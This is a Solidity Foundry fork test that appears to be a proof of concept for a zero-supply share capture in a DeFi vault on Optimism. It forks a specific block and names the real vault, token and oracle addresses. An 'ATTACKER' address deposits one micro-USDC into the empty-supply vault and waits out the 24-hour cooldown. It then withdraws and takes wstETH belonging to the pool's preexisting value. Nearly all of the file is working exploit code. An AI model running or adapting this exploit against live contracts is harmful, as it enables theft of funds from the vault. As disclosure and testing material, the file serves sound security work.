// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function warp(uint256 newTimestamp) external;
    function mockCall(address where, bytes calldata data, bytes calldata retdata) external;
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IPoolLogic {
    function deposit(address asset, uint256 amount) external returns (uint256);
    function withdraw(uint256 amount) external;
    function totalSupply() external view returns (uint256);
    function poolManagerLogic() external view returns (address);
    function privatePool() external view returns (bool);
    function getExitRemainingCooldown(address) external view returns (uint256);
}
interface IPML { function totalFundValue() external view returns (uint256); }
interface IAggregatorV3 { function latestRoundData() external view returns (uint80,int256,uint256,uint256,uint80); }

contract ForkProof {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant USDC_OP = 0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85;
    address constant USDC_HOLDER = 0x38d693cE1dF5AaDF7bC62595A37D667aD57922e5;
    address constant WSTETH = 0x1F32b1c2345538c0c6f582fCB022739c4A194Ebb;
    address constant VAULT = 0xA5d8b370578f9E9EEb9Cf7B7fad6cd5Ab7D99a64;
    address constant ATTACKER = address(0xA11CE);
    address constant USDC_AGG = 0x16a9FA2FDa030272Ce99B29CF780dFA30361E0f3;
    address constant WSTETH_AGG = 0x698B585CbC4407e2D54aa898B2600B53C68958f7;
    address constant AAVE_AGG = 0xfeDAac9fbfBB352Fc241855F1476BE1A7D362217;
    event log_named_uint(string key, uint256 val);

    function _refreshFeed(address agg) internal {
        (uint80 id, int256 ans, uint256 started, , uint80 round) = IAggregatorV3(agg).latestRoundData();
        vm.mockCall(agg, abi.encodeWithSelector(IAggregatorV3.latestRoundData.selector), abi.encode(id, ans, started, block.timestamp, round));
    }
    function _refreshFeeds() internal { _refreshFeed(USDC_AGG); _refreshFeed(WSTETH_AGG); _refreshFeed(AAVE_AGG); }

    function test_zeroSupplyCaptureAndControls() public {
        vm.createSelectFork("https://mainnet.optimism.io", 161150088);
        require(IPoolLogic(VAULT).totalSupply() == 0, "supply not zero");
        require(!IPoolLogic(VAULT).privatePool(), "private");
        uint256 tv = IPML(IPoolLogic(VAULT).poolManagerLogic()).totalFundValue();
        require(tv > 0, "no preexisting value");
        // negative control 1: withdraw with zero shares reverts
        vm.prank(ATTACKER);
        (bool ok0,) = VAULT.call(abi.encodeWithSignature("withdraw(uint256)", uint256(1)));
        require(!ok0, "zero-share withdraw should revert");
        // 1 micro-USDC capital from existing holder (test-only fork sourcing)
        vm.prank(USDC_HOLDER);
        IERC20(USDC_OP).transfer(ATTACKER, 1);
        vm.startPrank(ATTACKER);
        IERC20(USDC_OP).approve(VAULT, 1);
        uint256 minted = IPoolLogic(VAULT).deposit(USDC_OP, 1);
        vm.stopPrank();
        emit log_named_uint("preexisting totalFundValue", tv);
        emit log_named_uint("shares minted", minted);
        // negative control 2: 1 second short of 24h cooldown reverts
        vm.warp(block.timestamp + 86399);
        _refreshFeeds();
        vm.prank(ATTACKER);
        (bool ok1,) = VAULT.call(abi.encodeWithSignature("withdraw(uint256)", minted));
        require(!ok1, "early withdraw should revert");
        // cross cooldown and capture
        vm.warp(block.timestamp + 2);
        _refreshFeeds();
        uint256 wstBefore = IERC20(WSTETH).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IPoolLogic(VAULT).withdraw(minted);
        uint256 wstGained = IERC20(WSTETH).balanceOf(ATTACKER) - wstBefore;
        emit log_named_uint("wstETH gained", wstGained);
        require(wstGained == 2345314714706, "unexpected wstETH");
        require(IPoolLogic(VAULT).totalSupply() == 0, "supply not emptied");
    }
}
